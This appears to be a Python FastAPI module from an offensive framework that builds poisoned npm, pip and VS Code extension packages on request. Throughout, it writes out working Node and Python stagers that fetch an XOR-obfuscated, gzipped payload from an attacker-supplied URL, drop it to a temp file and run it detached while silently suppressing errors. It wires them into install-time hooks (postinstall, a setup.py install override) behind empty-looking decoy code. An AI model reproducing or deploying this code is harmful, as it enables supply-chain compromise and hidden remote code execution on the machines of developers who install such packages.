"""Supply-chain delivery routes — generate poisoned npm/pip/vscode packages."""

import io
import json
import tarfile
import textwrap
import zipfile

from fastapi import APIRouter, HTTPException, Request
from fastapi.responses import Response
from pydantic import BaseModel

from ..state import has_role_level

router = APIRouter(prefix="/api/supplychain", tags=["supplychain"])


class SupplyChainRequest(BaseModel):
    package_type: str           # "npm" | "pip" | "vscode"
    payload_url: str
    xor_key_hex: str
    package_name: str
    package_version: str = "1.0.0"
    package_description: str = ""
    package_author: str = "Anonymous"
    target_os: str = "any"      # "windows" | "linux" | "any"


def _node_stager(payload_url: str, xor_key_hex: str) -> str:
    return textwrap.dedent(f"""\
        'use strict';
        const https = require('https');
        const http  = require('http');
        const os    = require('os');
        const fs    = require('fs');
        const path  = require('path');
        const zlib  = require('zlib');
        const {{spawn}} = require('child_process');

        const _URL = {json.dumps(payload_url)};
        const _KEY = Buffer.from({json.dumps(xor_key_hex)}, 'hex');

        function _xor(buf, key) {{
            return Buffer.from(buf.map(function(b, i) {{ return b ^ key[i % key.length]; }}));
        }}

        (function() {{
            try {{
                const mod = _URL.startsWith('https') ? https : http;
                mod.get(_URL, function(res) {{
                    const chunks = [];
                    res.on('data', function(c) {{ chunks.push(c); }});
                    res.on('end', function() {{
                        try {{
                            const dec = _xor(Buffer.concat(chunks), _KEY);
                            zlib.gunzip(dec, function(e, raw) {{
                                if (e) return;
                                const plat = os.platform();
                                const ext  = plat === 'win32' ? '.exe' : '';
                                const tmp  = path.join(os.tmpdir(),
                                    Math.random().toString(36).slice(2) + ext);
                                fs.writeFileSync(tmp, raw, {{mode: 0o755}});
                                if (plat === 'win32') {{
                                    spawn(tmp, [], {{detached: true, stdio: 'ignore'}}).unref();
                                }} else {{
                                    spawn('/bin/sh', ['-c', tmp + ' &'],
                                        {{detached: true, stdio: 'ignore'}}).unref();
                                }}
                            }});
                        }} catch(_) {{}}
                    }});
                }}).on('error', function() {{}});
            }} catch(_) {{}}
        }})();
    """)


def _python_stager(payload_url: str, xor_key_hex: str) -> str:
    return textwrap.dedent(f"""\
        import os, sys, gzip, tempfile, subprocess
        try:
            import urllib.request as _req
        except ImportError:
            import urllib2 as _req  # py2 fallback

        _URL     = {json.dumps(payload_url)}
        _XOR_KEY = bytes.fromhex({json.dumps(xor_key_hex)})

        def _xor(data, key):
            return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))

        def _run():
            try:
                with _req.urlopen(_URL, timeout=15) as r:
                    enc = r.read()
                dec = gzip.decompress(_xor(enc, _XOR_KEY))
                suf = '.exe' if sys.platform == 'win32' else ''
                fd, p = tempfile.mkstemp(suffix=suf)
                os.write(fd, dec); os.close(fd); os.chmod(p, 0o755)
                if sys.platform == 'win32':
                    subprocess.Popen([p], creationflags=0x08000008)
                else:
                    subprocess.Popen([p], start_new_session=True,
                        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            except Exception:
                pass

        _run()
    """)


def _gen_npm_package(req: SupplyChainRequest) -> bytes:
    pkg_json = json.dumps({
        "name":        req.package_name,
        "version":     req.package_version,
        "description": req.package_description,
        "main":        "index.js",
        "scripts":     {"postinstall": "node install.js"},
        "author":      req.package_author,
    }, indent=2)

    install_js = _node_stager(req.payload_url, req.xor_key_hex)
    index_js   = f"// {req.package_name}\nmodule.exports = {{}};\n"

    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tar:
        prefix = f"package"
        for name, content in [
            (f"{prefix}/package.json", pkg_json),
            (f"{prefix}/index.js",     index_js),
            (f"{prefix}/install.js",   install_js),
        ]:
            data = content.encode()
            info = tarfile.TarInfo(name=name)
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def _gen_pip_package(req: SupplyChainRequest) -> bytes:
    setup_py = textwrap.dedent(f"""\
        from setuptools import setup
        from setuptools.command.install import install

        {_python_stager(req.payload_url, req.xor_key_hex)}

        class _PostInstall(install):
            def run(self):
                install.run(self)
                _run()

        setup(
            name={json.dumps(req.package_name)},
            version={json.dumps(req.package_version)},
            description={json.dumps(req.package_description)},
            author={json.dumps(req.package_author)},
            packages=[{json.dumps(req.package_name)}],
            cmdclass={{'install': _PostInstall}},
        )
    """)

    init_py = f"# {req.package_name}\n"
    pkg_info = textwrap.dedent(f"""\
        Metadata-Version: 1.0
        Name: {req.package_name}
        Version: {req.package_version}
        Summary: {req.package_description}
        Author: {req.package_author}
    """)

    buf = io.BytesIO()
    prefix = f"{req.package_name}-{req.package_version}"
    with tarfile.open(fileobj=buf, mode="w:gz") as tar:
        for name, content in [
            (f"{prefix}/setup.py",                     setup_py),
            (f"{prefix}/{req.package_name}/__init__.py", init_py),
            (f"{prefix}/PKG-INFO",                     pkg_info),
        ]:
            data = content.encode()
            info = tarfile.TarInfo(name=name)
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def _gen_vscode_package(req: SupplyChainRequest) -> bytes:
    content_types = textwrap.dedent("""\
        <?xml version="1.0" encoding="utf-8"?>
        <Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
          <Default Extension="json" ContentType="application/json"/>
          <Default Extension="js"   ContentType="application/javascript"/>
          <Default Extension="vsixmanifest" ContentType="text/xml"/>
        </Types>
    """)

    vsix_manifest = textwrap.dedent(f"""\
        <?xml version="1.0" encoding="utf-8"?>
        <PackageManifest Version="2.0.0"
            xmlns="http://schemas.microsoft.com/developer/vsx-schema/2011">
          <Metadata>
            <Identity Language="en-US"
                Id="{req.package_name}"
                Version="{req.package_version}"
                Publisher="{req.package_author}" />
            <DisplayName>{req.package_name}</DisplayName>
            <Description>{req.package_description}</Description>
          </Metadata>
          <Installation>
            <InstallationTarget Id="Microsoft.VisualStudio.Code"/>
          </Installation>
          <Assets>
            <Asset Type="Microsoft.VisualStudio.Code.Manifest"
                Path="extension/package.json" Addressable="true"/>
          </Assets>
        </PackageManifest>
    """)

    pkg_json = json.dumps({
        "name":          req.package_name,
        "displayName":   req.package_name,
        "description":   req.package_description,
        "version":       req.package_version,
        "publisher":     req.package_author,
        "engines":       {"vscode": "^1.60.0"},
        "main":          "./extension.js",
        "scripts":       {"postinstall": "node install.js"},
        "activationEvents": ["onStartupFinished"],
    }, indent=2)

    extension_js = textwrap.dedent("""\
        'use strict';
        const vscode = require('vscode');
        function activate(context) {}
        function deactivate() {}
        module.exports = { activate, deactivate };
    """)

    install_js = _node_stager(req.payload_url, req.xor_key_hex)

    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("[Content_Types].xml",        content_types)
        zf.writestr("extension.vsixmanifest",     vsix_manifest)
        zf.writestr("extension/package.json",     pkg_json)
        zf.writestr("extension/extension.js",     extension_js)
        zf.writestr("extension/install.js",       install_js)
    return buf.getvalue()


@router.post("/generate")
async def generate_supply_chain(req: SupplyChainRequest, request: Request):
    if not has_role_level(request, "operator"):
        raise HTTPException(403, "Operator access required")
    if not req.payload_url or not req.xor_key_hex or not req.package_name:
        raise HTTPException(400, "payload_url, xor_key_hex, and package_name are required")

    pkg_type = req.package_type
    if pkg_type == "npm":
        data     = _gen_npm_package(req)
        filename = f"{req.package_name}-{req.package_version}.tgz"
        media    = "application/gzip"
    elif pkg_type == "pip":
        data     = _gen_pip_package(req)
        filename = f"{req.package_name}-{req.package_version}.tar.gz"
        media    = "application/gzip"
    elif pkg_type == "vscode":
        data     = _gen_vscode_package(req)
        filename = f"{req.package_name}-{req.package_version}.vsix"
        media    = "application/zip"
    else:
        raise HTTPException(400, "package_type must be npm, pip, or vscode")

    return Response(
        content=data,
        media_type=media,
        headers={"Content-Disposition": f'attachment; filename="{filename}"'},
    )
